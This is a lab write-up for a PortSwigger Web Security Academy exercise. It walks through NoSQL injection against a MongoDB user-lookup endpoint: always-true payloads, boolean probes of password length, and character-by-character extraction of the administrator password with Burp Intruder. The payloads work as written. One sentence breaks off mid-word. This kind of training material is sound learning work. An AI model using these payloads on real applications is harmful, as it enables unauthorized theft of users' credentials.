---
title: "Data Extraction via NoSQL Injection | PortSwigger"
description: >-
  Data Extraction via NoSQL Injection notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Data Extraction via NoSQL Injection

### Exploiting NoSQL Injection to Extract Data

{% embed URL="https://portswigger.net/web-security/NoSQL-injection/lab-NoSQL-injection-extract-data" %}

**Lab Background**

The user search functionality of this lab is based on a database NoSQL **MongoDB**. /
She is vulnerable to a ** NoSQL injection**.

** Target:**/
Extract the user's password **administrator** and then log in to his account.

A valid account is provided:

* **Identifier:** `wiener`
* **Password:** `peter`

```bash
csrf=9FxorVglwXv5ZCx4bSUi29Bge07i8pJP&username=wiener&password=peter
```

<figure><img src="../../.gitbook/assets/{BFE9184B-88F3-460E-9E42-78A187F7CAF2}.png" alt=""><figcaption></figcaption></figure>

**Operation analysis**

After connecting to `wiener:peter`, the following request is sent in the background:

```bash
GET /user/lookup?user=
```

This query lists information about users.

* Example:

```bash
GET /user/lookup?user=administrator
```

<figure><img src="../../.gitbook/assets/{0DC947EF-F057-41E8-BCDB-1B9B1290954B}.png" alt=""><figcaption></figcaption></figure>

The frontend then displays:

```bash
Your username is: wiener (role: user)
```

<figure><img src="../../.gitbook/assets/{81BAFA7D-4AB2-4B1C-9688-EB45B0598C3D}.png" alt=""><figcaption></figcaption></figure>

**Detection of vulnerability NoSQL**

By injecting a single apostrophe:

```bash
administrator'
```

The server returns an error:

```terraform
{
  "message": "There was an error getting user details"
}
```

<figure><img src="../../.gitbook/assets/{84D85DEC-5577-4A66-B50F-6ACA05636613}.png" alt=""><figcaption></figcaption></figure>

However, by adding an always-true condition:

```bash
administrator' || true ||'
```

The request is accepted, confirming the presence of a ** NoSQL injection**.

**Extraction of password length**

The `this.password.length` attribute is used to determine the password size.

Test example:

```bash
wiener' && this.password.length <40 ||'
wiener' && this.password.length == 5 ||'
```

For this to work properly, it is necessary to **d

```bash
wiener' %26%26 this.password.length == 5 ||'
```

** Application to Administrator**

<figure><img src="../../.gitbook/assets/{173DC55C-8E48-41CB-937A-B2E25D67F63D}.png" alt=""><figcaption></figcaption></figure>

Repeating the method with the `administrator` user:

```bash
administrator' && this.password.length == 8 ||'
administrator' %26%26 this.password.length == 8 ||'
```

The condition is validated, indicating that the administrator's password contains **8 characters**.

<figure><img src="../../.gitbook/assets/{A3D23C39-D0D2-44F3-A65E-F138177D7C5C}.png" alt=""><figcaption></figcaption></figure>

**Extract character by character**

Then filter by position:

```bash
administrator' %26%26 this.password[0]=='X
```

This request is sent to **Intruder**.

<figure><img src="../../.gitbook/assets/{EF6F503B-6BCF-40F4-8E60-1FC47E633349}.png" alt=""><figcaption></figcaption></figure>

### ** Attack with Intruder**

<figure><img src="../../.gitbook/assets/{E67B048A-B9E4-4000-A200-A4071FA859B2}.png" alt=""><figcaption></figcaption></figure>

Attack type : **Cluster Bomb**

<figure><img src="../../.gitbook/assets/{C116629F-4883-4FD2-8680-7420ECF9D89C}.png" alt=""><figcaption></figcaption></figure>

Parameters:

* Character position: `0` to `7` values

<figure><img src="../../.gitbook/assets/{9229457B-E06D-4AF8-B3CB-D69AAAC36BA6}.png" alt=""><figcaption></figcaption></figure>

* Tested characters: alphabet (letter dictionary)

<figure><img src="../../.gitbook/assets/{88D2F94D-60E6-4A0E-8C2F-3F0C8057631C}.png" alt=""><figcaption></figcaption></figure>

By analyzing valid answers, the password is restored.

| number | lette |
| ------ | ----- |
| 0      | v     |
| 1      | x     |
| 2      | t     |
| 3      | r     |
| 4      | m     |
| 5      | e     |
| 6      | z     |
| 7      | s     |

<figure><img src="../../.gitbook/assets/{A2E7C85B-2FB6-4C42-9CEB-37D71CCE24B3}.png" alt=""><figcaption></figcaption></figure>

**Final result**

**Administrator user password:**

`vxtrmezs`

<figure><img src="../../.gitbook/assets/{A3688063-A0E5-48B6-A722-4F0007B5DE1D}.png" alt=""><figcaption></figcaption></figure>
